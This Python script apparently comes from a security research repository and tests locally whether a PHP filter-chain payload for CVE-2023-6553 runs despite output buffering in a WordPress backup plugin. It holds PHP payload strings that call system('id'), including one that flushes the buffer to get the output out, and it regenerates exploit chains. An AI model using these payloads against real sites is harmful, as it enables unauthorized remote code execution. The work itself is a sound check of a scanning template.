#!/usr/bin/env python3
"""D-103 follow-up — local verification that the 6553 filter chain is NOT discarded.

The lab measured a 0-byte body for the print-only payload because
``backup-heart.php`` does ``ob_start(); require_once(chain); ob_end_clean(); exit;``.
This script reproduces that exact buffering locally with the **shipped** chain and
with a control, and (optionally) regenerates the chain from the documented payload.

Usage:
    python3 verify_6553_buffering.py                       # harness only
    python3 verify_6553_buffering.py --generator PATH      # + chain regeneration

``--generator`` points at
https://github.com/synacktiv/php_filter_chain_generator/blob/main/php_filter_chain_generator.py
(the generator is not vendored into this repository).

Exit code 0 only when the shipped chain's stdout contains ``uid=... gid=...`` and
the control's stdout is empty.  This is LOCAL CLI evidence, not a lab measurement.
"""

from __future__ import annotations

import argparse
import base64
import importlib.util
import re
import subprocess
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve()
REPO = HERE.parents[4]
TEMPLATE = REPO / "experiments" / "methods" / "nuclei" / "templates" / "derived" / "CVE-2023-6553-impact.yaml"
PATTERN = re.compile(rb"uid=[0-9]+\([^)]+\)\s+gid=[0-9]+\([^)]+\)")

#: dashboard payload actually shipped in the template (documented in its description)
SHIPPED_PAYLOAD = '<?php ob_end_flush();system("id");die?>'
#: the print-only revision the lab measured at 0 bytes
LAB_FAILED_PAYLOAD = '<?php system("id");?>'
#: the full flush loop: correct, but its chain exceeds an 8 KiB HTTP header
LOOP_PAYLOAD = '<?php while(ob_get_level()){ob_end_flush();} system("id"); exit; ?>'


def header_value() -> str:
    """The Content-Dir value of the single raw request in the template."""
    text = TEMPLATE.read_text(encoding="utf-8")
    # only the ``http:`` section carries the real request; the description block
    # also mentions ``Content-Dir: php://filter/<chain>/resource=php://temp``.
    request_section = text.split("\nhttp:\n", 1)[1]
    for line in request_section.splitlines():
        if line.strip().lower().startswith("content-dir:"):
            return line.split(":", 1)[1].strip()
    raise SystemExit(f"no Content-Dir header in {TEMPLATE}")


def generate(payload: str, generator_path: Path) -> str:
    spec = importlib.util.spec_from_file_location("php_filter_chain_generator", generator_path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)  # type: ignore[union-attr]
    b64 = base64.b64encode(payload.encode("utf-8")).decode("ascii").replace("=", "")
    return module.generate_filter_chain(b64)


def harness(php_body: str) -> bytes:
    """Run ``ob_start(); <php_body>; ob_end_clean(); exit;`` as a subprocess."""
    script = "<?php\nob_start();\n" + php_body + "\nob_end_clean();\nexit;\n"
    with tempfile.TemporaryDirectory() as directory:
        path = Path(directory) / "harness.php"
        path.write_text(script, encoding="utf-8")
        result = subprocess.run(["php", str(path)], capture_output=True)
    return result.stdout


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--generator", type=Path, default=None,
                        help="path to the synacktiv php_filter_chain_generator.py")
    args = parser.parse_args()

    chain = header_value()
    print(f"template          : {TEMPLATE.relative_to(REPO)}")
    print(f"Content-Dir bytes : {len(chain.encode('utf-8'))}")
    print(f"chain prefix      : {chain[:60]}…")
    print(f"chain suffix      : …{chain[-40:]}")

    if args.generator:
        regenerated = generate(SHIPPED_PAYLOAD, args.generator)
        print(f"regenerated == shipped : {regenerated == chain}")
        for label, payload in (("shipped", SHIPPED_PAYLOAD),
                               ("print-only", LAB_FAILED_PAYLOAD),
                               ("full loop", LOOP_PAYLOAD)):
            candidate = generate(payload, args.generator)
            print(f"  {label:10s} payload={len(payload):3d}B chain={len(candidate):5d}B "
                  f"header_line={len(candidate) + len('Content-Dir: '):5d}B")
        if regenerated != chain:
            print("FAIL: the shipped header is not the chain of the documented payload")
            return 1

    print("\n-- control: ob_start(); system('id'); ob_end_clean(); exit; (print-only) --")
    control = harness("system('id');")
    print(f"stdout bytes      : {len(control)}")
    print(f"id line present   : {bool(PATTERN.search(control))}")

    legacy_output = None
    if args.generator:
        legacy_chain = generate(LAB_FAILED_PAYLOAD, args.generator)
        print("\n-- rev. 1 chain (print-only payload) through the same harness --")
        legacy_output = harness(f"include('{legacy_chain}');")
        print(f"stdout bytes      : {len(legacy_output)}")
        print(f"id line present   : {bool(PATTERN.search(legacy_output))}")

    print("\n-- shipped chain: ob_start(); include(chain); ob_end_clean(); exit; --")
    output = harness(f"include('{chain}');")
    match = PATTERN.search(output)
    print(f"stdout bytes      : {len(output)}")
    print(f"id line present   : {bool(match)}")
    print(f"first bytes       : {output[:120]!r}")

    ok = bool(match) and len(control) == 0
    if legacy_output is not None:
        ok = ok and len(legacy_output) == 0
    print(f"\nRESULT            : {'PASS' if ok else 'FAIL'}")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
